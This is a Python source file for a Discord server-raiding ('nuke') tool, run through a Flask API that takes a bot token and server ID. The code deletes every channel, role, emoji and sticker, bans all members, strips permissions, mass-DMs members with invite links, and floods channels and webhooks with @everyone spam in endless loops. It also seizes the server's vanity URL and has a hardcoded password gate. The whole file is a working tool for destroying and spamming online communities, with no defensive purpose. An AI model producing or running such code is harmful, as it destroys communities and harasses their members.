import discord
from discord.ext import commands
import asyncio
from flask import Flask, request, jsonify
import threading

app = Flask('')

# --- [ حـقـوق الــــعـــم الـكـويـتـي  ] ---
RIGHTS = "By kuwaiti, victor"
LINKS = "discord.gg/G9kkesBqsg , discord.gg/28EkJKq4uz"
SPAM_MSG = f"{RIGHTS}\n{LINKS} @everyone @here"
DM_MSG = f"{RIGHTS}\n{LINKS}"

# دالة تشغيل الأغنية (تنبيه في الكونسول للموقع)
def play_music():
    print("🎵 MUSIC STATUS: PLAYING 'AKLOH' REMIX...")

async def start_chaos(guild, options, is_boost=False):
    """المحرك المدمر - تنفيذ الاختيارات"""
    
    # 1. [تغيير الهوية] - حقوق الكويتي في كل مكان
    if options.get('rebrand'):
        asyncio.create_task(guild.edit(name="GROUP NODE #1999 BY KUWAITI"))

    # 2. [البرودكاست] - رسالة خاص للكل بالمنشن
    if options.get('broadcast'):
        for m in guild.members:
            if not m.bot: asyncio.create_task(m.send(f"{DM_MSG} {m.mention}"))

    # 3. [تصفية شاملة] - مسح رومات ورتب
    if options.get('clear'):
        for ch in guild.channels: asyncio.create_task(ch.delete())
        for rl in guild.roles:
            if not rl.managed and rl.name != "@everyone": asyncio.create_task(rl.delete())

    # 4. [باند الأعضاء] - طرد الكل بسرعة البرق
    if options.get('ban'):
        for m in guild.members:
            if m != guild.owner and not m.bot: asyncio.create_task(m.ban(reason=RIGHTS))

    # 5. [إنشاء رتب] - 250 رتبة (للعادي والبوستر)
    if options.get('roles'):
        for _ in range(250):
            asyncio.create_task(guild.create_role(name="KUWAITI UP", color=0xff0000))

    # 6. [إنشاء رومات + سبام] - 50 روم وسبام لاهب
    if options.get('channels'):
        for _ in range(50):
            async def room_logic():
                try:
                    ch = await guild.create_text_channel(name="group-node-1999")
                    while True:
                        await ch.send(SPAM_MSG)
                        await asyncio.sleep(0.3) # سرعة VIP
                except: pass
            asyncio.create_task(room_logic())

    # --- [ مـمـيزات الـبـوسـتـر الـمـطـورة (VIP) ] ---
    if is_boost:
        # أ. سبام ويهوك (سرعة خيالية دبل)
        if options.get('web_spam'):
            for ch in guild.text_channels:
                async def hook_logic(c):
                    try:
                        h = await c.create_webhook(name="KUWAITI DESTROYER")
                        while True: await h.send(SPAM_MSG); await asyncio.sleep(0.2)
                    except: pass
                asyncio.create_task(hook_logic(ch))

        # ب. تصفير الصلاحيات (Strip All)
        if options.get('strip'):
            for rl in guild.roles:
                try: asyncio.create_task(rl.edit(permissions=discord.Permissions.none()))
                except: pass

        # ج. حذف الميديا (إيموجيات وستيكرات)
        if options.get('purge_media'):
            for em in guild.emojis: asyncio.create_task(em.delete())
            for st in guild.stickers: asyncio.create_task(st.delete())

        # د. سحب فانيتي السيرفر
        try: await guild.edit(vanity_code="kuwaiti-on-top")
        except: pass

# --- [ نـظـام الـتـحـكم (API) ] ---
@app.route('/login', methods=['POST'])
def login():
    pw = request.json.get('password')
    if pw == "thanksforboost!":
        return jsonify({"type": "BOOSTER", "access": True})
    return jsonify({"type": "NORMAL", "access": False})

@app.route('/nuke', methods=['POST'])
def launch():
    data = request.json
    token, gid, opts, is_vip = data.get('token'), data.get('guild_id'), data.get('options'), data.get('is_vip')
    
    play_music() # تشغيل الأغنية عند البدء
    intents = discord.Intents.all()
    bot = commands.Bot(command_prefix=".", intents=intents)

    @bot.event
    async def on_ready():
        guild = bot.get_guild(int(gid))
        if guild: await start_chaos(guild, opts, is_vip)
        await bot.close()

    threading.Thread(target=lambda: bot.run(token)).start()
    return jsonify({"status": "SUCCESS", "rights": RIGHTS})

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=8080)
